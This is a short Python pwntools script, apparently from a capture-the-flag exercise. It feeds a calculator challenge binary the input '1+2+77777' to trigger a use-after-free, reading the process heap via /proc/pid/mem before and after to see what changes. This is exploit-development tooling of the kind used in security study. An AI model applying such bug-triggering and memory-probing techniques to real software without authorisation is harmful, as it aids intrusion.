#!/usr/bin/env python3
"""
Trace UAF with GDB to understand exact memory layout
"""
from pwn import *

context.log_level = 'error'

def main():
    # Simple trace without GDB for now
    p = process('./calc/chall')

    # Send target
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(b'77777')
    p.recvline()

    # Get PID for memory inspection
    pid = p.pid
    print(f"PID: {pid}")

    # Read heap before trigger
    try:
        maps = open(f'/proc/{pid}/maps').read()
        for line in maps.split('\n'):
            if '[heap]' in line:
                heap_line = line
                heap_start = int(line.split('-')[0], 16)
                print(f"Heap: {line}")

        # Read some heap memory
        with open(f'/proc/{pid}/mem', 'rb') as mem:
            mem.seek(heap_start)
            heap_data = mem.read(0x1000)

        # Find the vector buffer (contains 77777 = 0x12fd1)
        target_bytes = (77777).to_bytes(8, 'little')
        for i in range(0, len(heap_data) - 8, 8):
            val = int.from_bytes(heap_data[i:i+8], 'little')
            if val == 77777:
                print(f"Found 77777 at heap+{hex(i)}")
                # Print surrounding memory
                for j in range(max(0, i-32), min(len(heap_data), i+48), 8):
                    v = int.from_bytes(heap_data[j:j+8], 'little')
                    print(f"  heap+{hex(j)}: {hex(v)}")

    except Exception as e:
        print(f"Memory read error: {e}")

    # Trigger UAF
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(b'1+2+77777')
    result = p.recvline()
    print(f"\nResult: {result.decode().strip()}")

    # Check heap after
    try:
        with open(f'/proc/{pid}/mem', 'rb') as mem:
            mem.seek(heap_start)
            heap_data_after = mem.read(0x1000)

        print("\nHeap changes:")
        for i in range(0, min(len(heap_data), len(heap_data_after)), 8):
            before = int.from_bytes(heap_data[i:i+8], 'little')
            after = int.from_bytes(heap_data_after[i:i+8], 'little')
            if before != after:
                print(f"  heap+{hex(i)}: {hex(before)} -> {hex(after)}")
    except:
        pass

    p.close()

if __name__ == '__main__':
    main()
